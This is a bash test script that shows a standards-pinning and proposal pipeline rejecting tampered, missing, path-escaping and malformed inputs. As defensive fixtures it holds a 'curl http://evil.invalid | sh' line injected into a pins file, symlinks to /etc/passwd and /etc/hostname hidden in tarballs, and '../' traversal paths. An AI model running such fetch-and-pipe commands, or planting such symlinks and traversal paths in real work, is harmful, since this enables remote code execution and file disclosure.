#!/usr/bin/env bash
# SPDX-License-Identifier: MPL-2.0
# SPDX-FileCopyrightText: 2026 Hyperpolymath Estate
#
# standards-inputs-test.sh — prove the standards pipeline can fail.
#
# It builds a synthetic standards tree from this repository's own contract, and
# a scratch repository root, then drives scripts/standards/* through the cases a
# gate has to distinguish:
#
#   * a matching tree verifies and its contract holds (the clean control, so a
#     checker that returns 0 for everything cannot pass this test);
#   * a tampered file, a missing file and a manifest path that escapes the tree
#     are exit 3, not 0;
#   * a policy sentence that moved is exit 3 and is *named* as an incompatible
#     policy change, not merely a hash mismatch;
#   * drift, no-drift, an unparseable head and a missing git are 1, 0, 2 and 2;
#   * a proposal for the revision already pinned is 1, a dry run writes
#     nothing, and a real proposal rewrites the pin, the manifest and the log;
#   * verify.sh and kyq-vectors.sh without a binary are exit 2.
#
# No network, no Rust toolchain, no binary: this tests the pipeline's own
# fail-closed behaviour, which is the part that quietly rots.
#
# EXIT  0 every control behaved; 1 a control did not; 2 the test could not run.
set -euo pipefail

# Synthetic repositories must not invoke a developer's signing agent, hooks or
# credential helpers. This subprocess only creates disposable fixture commits;
# the production publisher's signing requirements are unchanged.
# Clear the complete Git namespace, including repository locations, injected
# config, author/committer identities and dates. New Git variables must not
# silently reintroduce dependence on the developer's environment.
for git_env_name in "${!GIT_@}"; do
  unset "$git_env_name"
done
export GIT_CONFIG_GLOBAL=/dev/null
export GIT_CONFIG_NOSYSTEM=1
export GIT_TERMINAL_PROMPT=0

repo_root="$(cd -- "${0%/*}/../.." && pwd)"
scripts="$repo_root/scripts/standards"
contract="$repo_root/.ci/standards-contract.tsv"
work="$(mktemp -d)"
trap 'rm -rf -- "$work"' EXIT

# Older Git versions do not recognise GIT_CONFIG_GLOBAL. Give them empty
# traditional config locations too, and never copy caller-provided init hooks.
mkdir -p "$work/home" "$work/xdg" "$work/git-template"
export HOME="$work/home" XDG_CONFIG_HOME="$work/xdg"
export GIT_TEMPLATE_DIR="$work/git-template"

pass=0
fail=0

# expect WANT LABEL COMMAND... — run COMMAND and compare its exit code.
expect() {
  local want="$1" label="$2" got=0
  shift 2
  "$@" >"$work/out" 2>&1 || got=$?
  if [ "$got" = "$want" ]; then
    pass=$((pass + 1))
    printf '  ok    %s\n' "$label"
  else
    fail=$((fail + 1))
    printf '  FAIL  %s (wanted exit %s, got %s)\n' "$label" "$want" "$got" >&2
    sed 's/^/        /' "$work/out" >&2
  fi
}

# said NEEDLE LABEL — assert the last command's output mentions NEEDLE.
said() {
  if grep -qF -- "$1" "$work/out"; then
    pass=$((pass + 1))
    printf '  ok    %s\n' "$2"
  else
    fail=$((fail + 1))
    printf '  FAIL  %s (output never said %s)\n' "$2" "$1" >&2
    sed 's/^/        /' "$work/out" >&2
  fi
}

# same LABEL — a direct assertion, counted like every other control.
same() {
  if [ "$1" = "$2" ]; then
    pass=$((pass + 1))
    printf '  ok    %s\n' "$3"
  else
    fail=$((fail + 1))
    printf '  FAIL  %s (%s != %s)\n' "$3" "$1" "$2" >&2
  fi
}

for tool in sha256sum bash awk sed grep find mktemp; do
  command -v "$tool" >/dev/null 2>&1 || {
    printf 'standards-inputs-test: %s is not on PATH\n' "$tool" >&2
    exit 2
  }
done
[ -f "$contract" ] || {
  printf 'standards-inputs-test: no contract at %s\n' "$contract" >&2
  exit 2
}

# ---------------------------------------------------------------------------
# A scratch repository root, and synthetic standards trees built from the real
# contract: `old` is what the scratch pin records, `new` is a compatible
# revision of it, `moved` has one policy sentence reworded.
# ---------------------------------------------------------------------------
scratch="$work/repo"
mkdir -p "$scratch/.ci"
cp -- "$contract" "$scratch/.ci/standards-contract.tsv"
printf 'date\trevision\tprevious\tmanifest_sha256\tsource\n' >"$scratch/.ci/standards-revisions.tsv"
cat >"$scratch/.ci/pins.sh" <<'PINS'
# scratch pin file for scripts/tests/standards-inputs-test.sh
readonly STANDARDS_REPOSITORY='metadatastician/standards'
readonly STANDARDS_URL_BASE="${STANDARDS_URL_BASE:-https://codeload.github.com}"
readonly STANDARDS_REV='1111111111111111111111111111111111111111'
PINS

# make_tree DIR VARIANT [SKIP_LITERAL] — one line per contract assertion, so the
# tree satisfies the contract unless SKIP_LITERAL is removed from it.
make_tree() {
  local tree="$1" variant="$2" skip="${3:-}"
  rm -rf -- "$tree"
  mkdir -p -- "$tree"
  while IFS=$'\t' read -r role path literal; do
    if [ -n "$skip" ] && [ "$literal" = "$skip" ]; then
      continue
    fi
    mkdir -p -- "$tree/${path%/*}"
    printf '%s: %s\n' "$role" "$literal" >>"$tree/$path"
  done < <(awk -F'\t' '!/^#/ && NF==3' "$contract")
  mkdir -p -- "$tree/extra"
  printf 'pinned, not part of the contract (%s)\n' "$variant" >"$tree/extra/fixture.txt"
}

old="$work/old"
new="$work/new"
moved="$work/moved"
skip_literal="$(awk -F'\t' '$1=="rule-j-1" {print $3; exit}' "$contract")"
make_tree "$old" old
make_tree "$new" new
make_tree "$moved" moved "$skip_literal"

# The manifest the scratch pin records: the contract paths plus one extra file.
(
  cd "$old"
  find . -type f | sed 's|^\./||' | sort | xargs sha256sum
) >"$scratch/.ci/standards.sha256"

echo 'contract.sh'
expect 0 'the clean control: the synthetic tree satisfies the contract' \
  bash "$scripts/contract.sh" --root "$scratch" --tree "$old"
said 'assertion(s) over' 'it reports how many assertions held'
expect 3 'a moved policy sentence is an incompatible policy change' \
  bash "$scripts/contract.sh" --root "$scratch" --tree "$moved"
said 'INCOMPATIBLE POLICY CHANGE' 'it names the change as incompatible'
said "$skip_literal" 'it quotes the sentence that moved'
mkdir -p "$work/empty-tree"
expect 3 'a tree with no pinned files fails the contract' \
  bash "$scripts/contract.sh" --root "$scratch" --tree "$work/empty-tree"

echo 'fetch.sh'
expect 0 'a recorded tree verifies against its manifest' \
  bash "$scripts/fetch.sh" --root "$scratch" --source "$old"
said 'verified' 'it says how many files it verified'

tampered="$work/tampered"
cp -a "$old" "$tampered"
printf 'drift\n' >>"$tampered/scripts/check-ijson-jcs.sh"
expect 3 'a tampered file is detected' \
  bash "$scripts/fetch.sh" --root "$scratch" --source "$tampered"
said 'pinned file changed' 'it names the hash mismatch'

missing="$work/missing"
cp -a "$old" "$missing"
rm -f -- "$missing/scripts/check-ijson-jcs.sh"
expect 3 'a missing pinned file is detected' \
  bash "$scripts/fetch.sh" --root "$scratch" --source "$missing"
said 'pinned file missing' 'it names the missing file'

escaping="$work/escaping"
cp -a "$scratch" "$escaping"
printf '%s  ../outside\n' \
  0000000000000000000000000000000000000000000000000000000000000000 \
  >>"$escaping/.ci/standards.sha256"
expect 3 'a manifest path that escapes the tree is refused' \
  bash "$scripts/fetch.sh" --root "$escaping" --source "$old"
said 'escapes the tree' 'it says why'

expect 2 'a revision that is not a full commit is refused' \
  bash "$scripts/fetch.sh" --root "$scratch" --rev deadbeef --source "$old"
expect 2 'no network and no cache is exit 2, not a pass' \
  bash "$scripts/fetch.sh" --root "$scratch" --rev 2222222222222222222222222222222222222222 --no-download

echo 'detect.sh'
expect 0 'no drift when the head is the pin' \
  bash "$scripts/detect.sh" --root "$scratch" --head 1111111111111111111111111111111111111111
said 'drift=false' 'it reports no drift'
expect 1 'drift when the head is another commit' \
  bash "$scripts/detect.sh" --root "$scratch" --head 2222222222222222222222222222222222222222
said 'drift=true' 'it reports drift'
expect 1 'json output is available' \
  bash "$scripts/detect.sh" --root "$scratch" --head 2222222222222222222222222222222222222222 --format json
said '"drift":true' 'the json says drift'
expect 2 'an unparseable head is exit 2' \
  bash "$scripts/detect.sh" --root "$scratch" --head not-a-commit
if command -v git >/dev/null 2>&1; then
  expect 2 'a missing git is exit 2, never "no drift"' \
    env PATH=/nonexistent-standards-test /bin/bash "$scripts/detect.sh" --root "$scratch"
fi

echo 'propose.sh'
expect 1 'proposing the revision already pinned is a no-op' \
  bash "$scripts/propose.sh" --root "$scratch" --rev 1111111111111111111111111111111111111111
said 'already pinned' 'it says so'
expect 3 'a candidate that drops a pinned file is refused' \
  bash "$scripts/propose.sh" --root "$scratch" --rev 2222222222222222222222222222222222222222 --source "$missing"
said 'no longer carries a pinned input' 'it says why'
expect 3 'a candidate whose policy moved is refused' \
  bash "$scripts/propose.sh" --root "$scratch" --rev 2222222222222222222222222222222222222222 --source "$moved"
said 'INCOMPATIBLE POLICY CHANGE' 'it names the incompatible change'

before_pin="$(cat "$scratch/.ci/pins.sh")"
before_manifest="$(cat "$scratch/.ci/standards.sha256")"
expect 0 'a dry run reports a compatible proposal' \
  bash "$scripts/propose.sh" --root "$scratch" --rev 2222222222222222222222222222222222222222 --source "$new" --dry-run
said 'CHANGED extra/fixture.txt' 'it names the recorded hash that moves'
said '--dry-run, nothing written' 'it says it wrote nothing'
same "$(cat "$scratch/.ci/pins.sh")" "$before_pin" 'the dry run left the pin alone'
same "$(cat "$scratch/.ci/standards.sha256")" "$before_manifest" 'the dry run left the manifest alone'

expect 0 'a compatible proposal is written' \
  bash "$scripts/propose.sh" --root "$scratch" --rev 2222222222222222222222222222222222222222 --source "$new"
said 'wrote .ci/pins.sh' 'it says what it wrote'
expect 0 'the new pin verifies against the new manifest' \
  bash "$scripts/fetch.sh" --root "$scratch" --source "$new"
expect 0 'the new pin still satisfies the contract' \
  bash "$scripts/contract.sh" --root "$scratch" --tree "$new"
same "$(grep -c "^readonly STANDARDS_REV='2222222222222222222222222222222222222222'$" "$scratch/.ci/pins.sh")" 1 'the pin names the candidate revision exactly once'
same "$(wc -l <"$scratch/.ci/standards-revisions.tsv" | tr -d ' ')" 2 'the proposal appended one revision record'

echo 'verify.sh and kyq-vectors.sh cannot run without a binary'
expect 2 'verify.sh with no binary is exit 2, not a pass' \
  bash "$scripts/verify.sh" --root "$scratch" --no-build --binary "$work/does-not-exist" --source "$new"
expect 2 'kyq-vectors.sh with no binary is exit 2' \
  bash "$scripts/kyq-vectors.sh" verify --root "$repo_root" --binary "$work/does-not-exist"

# A binary that reproduces nothing must not verify. This is the control that
# keeps "the vectors passed" from meaning "the script exited 0".
stub="$work/stub-binary"
printf '#!/usr/bin/env bash\nexit 0\n' >"$stub"
chmod +x "$stub"
kyq_copy="$work/kyq"
cp -a "$repo_root/interop/kyq" "$kyq_copy"
expect 1 'a binary that reproduces no vector is a finding' \
  bash "$scripts/kyq-vectors.sh" verify --dir "$kyq_copy" --binary "$stub"
said 'FAIL' 'it names the cases that differ'
same "$(sha256sum <"$kyq_copy/vectors.sha256")" \
  "$(sha256sum <"$repo_root/interop/kyq/vectors.sha256")" \
  'a failed verify leaves the manifest alone'

# Re-recording may not delete a curated refusal assertion to make itself pass.
mkdir -p "$kyq_copy/vectors/99-stub-curated"
printf 'canon\n' >"$kyq_copy/vectors/99-stub-curated/cmd"
printf '{"b":1,"a":2}\n' >"$kyq_copy/vectors/99-stub-curated/stdin"
printf 'INVALID stub\n' >"$kyq_copy/vectors/99-stub-curated/expect.stdout_prefix"
printf '1\n' >"$kyq_copy/vectors/99-stub-curated/expect.exit"
manifest_before="$(sha256sum <"$kyq_copy/vectors.sha256")"
expect 1 're-recording refuses to drop a curated assertion' \
  bash "$scripts/kyq-vectors.sh" write --dir "$kyq_copy" --binary "$stub"
said 'REFUSED' 'it names the vector it refused'
same "$(sha256sum <"$kyq_copy/vectors.sha256")" "$manifest_before" \
  'a refused re-record leaves the manifest alone'
same "$(cat "$kyq_copy/vectors/99-stub-curated/expect.stdout_prefix")" 'INVALID stub' \
  'the curated assertion is still there'

echo 'publish-proposal.sh'
if command -v git >/dev/null 2>&1; then
  (
    cd "$scratch" &&
      git init -q &&
      git config user.email "test@example.invalid" &&
      git config user.name "standards test" &&
      git add -A &&
      git commit -qm base
  )
  candidate=2222222222222222222222222222222222222222
  mkdir -p "$scratch/.ci/receipts"
  receipt="$scratch/.ci/receipts/2026-11-01T000000Z-$candidate.json"
  printf '{"verdict":"accepted"}\n' >"$receipt"

  expect 0 'a proposal dry run publishes nothing' \
    bash "$scripts/publish-proposal.sh" --root "$scratch" --dry-run "$candidate"
  said 'branch: standards/proposal-222222222222' 'it names the branch'
  said 'previous revision: `1111111111111111111111111111111111111111`' \
    'it took the previous revision from the revision log, not the new pin'

  expect 2 'a real proposal without the estate credential and signing key is refused' \
    env -u ESTATE_TOKEN -u STANDARDS_SIGNING_KEY -u STANDARDS_SIGNING_KEY_ID \
    bash "$scripts/publish-proposal.sh" --root "$scratch" "$candidate"
  said 'must all be provisioned' 'it names the missing credentials'

  mv -- "$receipt" "$work/hidden-receipt.json"
  expect 2 'a proposal without an accepted receipt is refused' \
    bash "$scripts/publish-proposal.sh" --root "$scratch" "$candidate"
  said 'no receipt for' 'it says which receipt is missing'
  mv -- "$work/hidden-receipt.json" "$receipt"

  printf 'not part of the proposal\n' >"$scratch/outside.txt"
  git -C "$scratch" add -- outside.txt
  expect 2 'a proposal may stage nothing outside .ci/' \
    bash "$scripts/publish-proposal.sh" --root "$scratch" "$candidate"
  said 'may only change .ci/' 'it names the rule'
  rm -f -- "$scratch/outside.txt"
  git -C "$scratch" reset -q
  # Commit the receipt so that .ci/ really is clean for the next control.
  git -C "$scratch" add -A
  git -C "$scratch" commit -qm receipt

  expect 2 'a proposal with no staged change is refused' \
    bash "$scripts/publish-proposal.sh" --root "$scratch" "$candidate"
  said 'nothing staged' 'it says there is nothing to publish'
fi

echo 'delta.sh and ancestry.sh (the verify -> publish hand-off)'
if command -v jq >/dev/null 2>&1 && command -v tar >/dev/null 2>&1; then
  d_old=1111111111111111111111111111111111111111
  d_new=3333333333333333333333333333333333333333
  trusted="$work/trusted"
  rm -rf -- "$trusted"
  mkdir -p "$trusted/.ci/receipts"
  cp -- "$contract" "$trusted/.ci/standards-contract.tsv"
  cat >"$trusted/.ci/pins.sh" <<PINS
readonly STANDARDS_REPOSITORY='metadatastician/standards'
readonly STANDARDS_REV='$d_old'
PINS
  printf 'date\trevision\tprevious\tmanifest_sha256\tsource\n' >"$trusted/.ci/standards-revisions.tsv"
  printf '%s  a.txt\n' "$(printf 'a' | sha256sum | cut -d' ' -f1)" >"$trusted/.ci/standards.sha256"

  # build_delta DIR — a well-formed proposal for $d_new, which tests then break.
  build_delta() {
    local dir="$1" sha
    rm -rf -- "$dir"
    mkdir -p "$dir/.ci/receipts" "$dir/target/ci"
    sed "s/$d_old/$d_new/" "$trusted/.ci/pins.sh" >"$dir/.ci/pins.sh"
    printf '%s  a.txt\n%s  b.txt\n' "$(printf 'a' | sha256sum | cut -d' ' -f1)" \
      "$(printf 'b' | sha256sum | cut -d' ' -f1)" >"$dir/.ci/standards.sha256"
    sha="$(sha256sum <"$dir/.ci/standards.sha256" | cut -d' ' -f1)"
    cp -- "$trusted/.ci/standards-revisions.tsv" "$dir/.ci/standards-revisions.tsv"
    printf '2026-12-01T00:00:00Z\t%s\t%s\t%s\tsrc\n' "$d_new" "$d_old" "$sha" >>"$dir/.ci/standards-revisions.tsv"
    printf '{"schema":"ijson-jcs/standards-receipt/1","verdict":"accepted","standards":{"revision":"%s","manifest_sha256":"%s"},"checks":[{"name":"x"}]}\n' \
      "$d_new" "$sha" | jq -cS . >"$dir/.ci/receipts/2026-12-01T000000Z-$d_new.json"
    printf 'what changed\n' >"$dir/target/ci/proposal.txt"
  }
  pack() { tar -czf "$2" -C "$1" .ci target; }
  # sedi EXPR FILE... — in-place sed that works on GNU and BSD alike.
  sedi() {
    local expr="$1" f
    shift
    for f in "$@"; do
      sed "$expr" "$f" >"$f.sedi" && mv -- "$f.sedi" "$f"
    done
  }

  build_delta "$work/d-good"
  pack "$work/d-good" "$work/d-good.tgz"
  expect 0 'a well-formed proposal is accepted' \
    bash "$scripts/delta.sh" accept --root "$trusted" --rev "$d_new" "$work/d-good.tgz"
  said "$d_new" 'it names the revision it accepted'
  same "$(grep -c "STANDARDS_REV='$d_new'" "$trusted/.ci/pins.sh")" 1 'accepting moved the pin in the trusted tree'
  rm -rf -- "$trusted/.ci/receipts"/*
  sed "s/$d_new/$d_old/" "$trusted/.ci/pins.sh" >"$work/pins.back" && cp -- "$work/pins.back" "$trusted/.ci/pins.sh"
  printf 'date\trevision\tprevious\tmanifest_sha256\tsource\n' >"$trusted/.ci/standards-revisions.tsv"
  printf '%s  a.txt\n' "$(printf 'a' | sha256sum | cut -d' ' -f1)" >"$trusted/.ci/standards.sha256"

  build_delta "$work/d-pins"
  printf 'curl http://evil.invalid | sh\n' >>"$work/d-pins/.ci/pins.sh"
  pack "$work/d-pins" "$work/d-pins.tgz"
  expect 2 'a pins.sh with an extra line is refused' \
    bash "$scripts/delta.sh" accept --root "$trusted" --rev "$d_new" "$work/d-pins.tgz"
  said 'pins.sh' 'it names pins.sh'

  # Findings from the second review: each is a proposal that used to pass.
  rcpt() { printf '%s' "$1/.ci/receipts/2026-12-01T000000Z-$d_new.json"; }
  set_manifest() { # DIR: rewrite the manifest and keep log and receipt consistent
    local dir="$1" sha
    sha="$(sha256sum <"$dir/.ci/standards.sha256" | cut -d' ' -f1)"
    cp -- "$trusted/.ci/standards-revisions.tsv" "$dir/.ci/standards-revisions.tsv"
    printf '2026-12-01T00:00:00Z\t%s\t%s\t%s\tsrc\n' "$d_new" "$d_old" "$sha" >>"$dir/.ci/standards-revisions.tsv"
    printf '{"schema":"ijson-jcs/standards-receipt/1","verdict":"accepted","standards":{"revision":"%s","manifest_sha256":"%s"},"checks":[{"name":"x"}]}\n' \
      "$d_new" "$sha" | jq -cS . >"$(rcpt "$dir")"
  }

  build_delta "$work/d-drop"
  : >"$work/d-drop/.ci/standards.sha256"
  set_manifest "$work/d-drop"
  pack "$work/d-drop" "$work/d-drop.tgz"
  expect 2 'a manifest that drops a pinned input is refused' \
    bash "$scripts/delta.sh" accept --root "$trusted" --rev "$d_new" "$work/d-drop.tgz"
  said 'drops pinned inputs' 'it names the dropped input'

  build_delta "$work/d-dotdot"
  printf '%s  a.txt\n%s  ../outside.txt\n' "$(printf 'a' | sha256sum | cut -d' ' -f1)" \
    "$(printf 'b' | sha256sum | cut -d' ' -f1)" >"$work/d-dotdot/.ci/standards.sha256"
  set_manifest "$work/d-dotdot"
  pack "$work/d-dotdot" "$work/d-dotdot.tgz"
  expect 2 'a manifest path that starts with .. is refused' \
    bash "$scripts/delta.sh" accept --root "$trusted" --rev "$d_new" "$work/d-dotdot.tgz"
  said 'outside the tree' 'it names the rule'

  build_delta "$work/d-logsha"
  sedi "s/\t[0-9a-f]\{64\}\tsrc/\t$(printf 'f%.0s' $(seq 64))\tsrc/" "$work/d-logsha/.ci/standards-revisions.tsv"
  pack "$work/d-logsha" "$work/d-logsha.tgz"
  expect 2 'a log record whose digest is not the manifest digest is refused' \
    bash "$scripts/delta.sh" accept --root "$trusted" --rev "$d_new" "$work/d-logsha.tgz"
  said 'for this manifest' 'it names the log and manifest binding'

  build_delta "$work/d-twodocs"
  { printf '{}\n'; cat "$(rcpt "$work/d-twodocs")"; } >"$work/two.json"
  cp -- "$work/two.json" "$(rcpt "$work/d-twodocs")"
  pack "$work/d-twodocs" "$work/d-twodocs.tgz"
  expect 2 'a receipt holding two JSON documents is refused' \
    bash "$scripts/delta.sh" accept --root "$trusted" --rev "$d_new" "$work/d-twodocs.tgz"
  said 'not an accepted receipt' 'it names the rule'

  build_delta "$work/d-spaced"
  jq . "$(rcpt "$work/d-spaced")" >"$work/spaced.json"
  cp -- "$work/spaced.json" "$(rcpt "$work/d-spaced")"
  pack "$work/d-spaced" "$work/d-spaced.tgz"
  expect 2 'a receipt that is not canonical bytes is refused' \
    bash "$scripts/delta.sh" accept --root "$trusted" --rev "$d_new" "$work/d-spaced.tgz"
  said 'canonical' 'it names the rule'

  build_delta "$work/d-extra"
  mkdir -p "$work/d-extra/.github"
  printf 'x\n' >"$work/d-extra/.github/evil.yml"
  tar -czf "$work/d-extra.tgz" -C "$work/d-extra" .ci target .github
  expect 2 'a path outside .ci/ and target/ci/ is refused' \
    bash "$scripts/delta.sh" accept --root "$trusted" --rev "$d_new" "$work/d-extra.tgz"
  said 'unexpected path' 'it names the rule'

  build_delta "$work/d-link"
  ln -s /etc/passwd "$work/d-link/.ci/receipts/2026-12-02T000000Z-$d_new.json"
  pack "$work/d-link" "$work/d-link.tgz"
  expect 2 'a symlink in the tarball is refused' \
    bash "$scripts/delta.sh" accept --root "$trusted" --rev "$d_new" "$work/d-link.tgz"

  # A symlink followed by thousands of plain entries must still be refused: an
  # early-exiting reader of the listing used to let it through under pipefail.
  build_delta "$work/d-pipe"
  rm -f "$work/d-pipe/target/ci/proposal.txt"
  ln -s /etc/hostname "$work/d-pipe/target/ci/proposal.txt"
  many=()
  for _ in $(seq 1 6000); do many+=(target/ci); done
  tar -czf "$work/d-pipe.tgz" -C "$work/d-pipe" .ci target/ci/proposal.txt "${many[@]}"
  expect 2 'a symlink hidden before thousands of entries is still refused' \
    bash "$scripts/delta.sh" accept --root "$trusted" --rev "$d_new" "$work/d-pipe.tgz"

  build_delta "$work/d-rewrite"
  sedi '1s/^date/DATE/' "$work/d-rewrite/.ci/standards-revisions.tsv"
  pack "$work/d-rewrite" "$work/d-rewrite.tgz"
  expect 2 'a rewritten earlier log line is refused' \
    bash "$scripts/delta.sh" accept --root "$trusted" --rev "$d_new" "$work/d-rewrite.tgz"
  said 'rewrote an earlier line' 'it names the rule'

  build_delta "$work/d-verdict"
  sedi 's/"accepted"/"rejected"/' "$work/d-verdict/.ci/receipts/"*.json
  pack "$work/d-verdict" "$work/d-verdict.tgz"
  expect 2 'a receipt that is not accepted is refused' \
    bash "$scripts/delta.sh" accept --root "$trusted" --rev "$d_new" "$work/d-verdict.tgz"

  build_delta "$work/d-mismatch"
  sedi "s/$d_new/4444444444444444444444444444444444444444/" "$work/d-mismatch/.ci/receipts/"*.json
  pack "$work/d-mismatch" "$work/d-mismatch.tgz"
  expect 2 'a receipt for another revision is refused' \
    bash "$scripts/delta.sh" accept --root "$trusted" --rev "$d_new" "$work/d-mismatch.tgz"

  expect 0 'export collects a proposal' \
    bash "$scripts/delta.sh" export --root "$work/d-good" --rev "$d_new" "$work/exported.tgz"
  expect 0 'an exported proposal is accepted by the trusted tree' \
    bash "$scripts/delta.sh" accept --root "$trusted" --rev "$d_new" "$work/exported.tgz"

  # ancestry.sh against a gh stub that reports a canned comparison status.
  mkdir -p "$work/bin"
  cat >"$work/bin/gh" <<'GH'
#!/usr/bin/env bash
# compare against the tracked branch answers GH_STUB_REACH, anything else GH_STUB_STATUS
case "$2" in
  *...main) status="${GH_STUB_REACH:-ahead}" ;;
  *) status="$GH_STUB_STATUS" ;;
esac
case "$status" in
  fail) echo "HTTP 404" >&2; exit 1 ;;
  *) printf '%s\n' "$status" ;;
esac
GH
  chmod +x "$work/bin/gh"
  expect 0 'a candidate that is ahead of the pin and on upstream passes' \
    env PATH="$work/bin:$PATH" GH_STUB_STATUS=ahead GH_STUB_REACH=ahead bash "$scripts/ancestry.sh" "$d_old" "$d_new"
  expect 0 'a candidate that is the upstream head passes' \
    env PATH="$work/bin:$PATH" GH_STUB_STATUS=ahead GH_STUB_REACH=identical bash "$scripts/ancestry.sh" "$d_old" "$d_new"
  expect 2 'a candidate that is behind the pin is refused (rollback)' \
    env PATH="$work/bin:$PATH" GH_STUB_STATUS=behind bash "$scripts/ancestry.sh" "$d_old" "$d_new"
  expect 2 'a diverged candidate is refused' \
    env PATH="$work/bin:$PATH" GH_STUB_STATUS=diverged bash "$scripts/ancestry.sh" "$d_old" "$d_new"
  expect 2 'a fork-only commit ahead of the pin but not on upstream is refused' \
    env PATH="$work/bin:$PATH" GH_STUB_STATUS=ahead GH_STUB_REACH=diverged bash "$scripts/ancestry.sh" "$d_old" "$d_new"
  said 'not reachable' 'it says the revision is not on the tracked branch'
  expect 2 'a comparison that cannot be made is refused, not passed' \
    env PATH="$work/bin:$PATH" GH_STUB_STATUS=fail bash "$scripts/ancestry.sh" "$d_old" "$d_new"
fi

echo 'this repository'
real_pin="$(
  # shellcheck disable=SC1091
  . "$repo_root/.ci/pins.sh"
  printf '%s\n' "$STANDARDS_REV"
)"
expect 0 'the real pin reports no drift against itself' \
  bash "$scripts/detect.sh" --root "$repo_root" --head "$real_pin"
expect 0 'the real contract lists its assertions' \
  bash "$scripts/contract.sh" --root "$repo_root" --list

printf 'passed %d, failed %d\n' "$pass" "$fail"
[ "$fail" -eq 0 ]
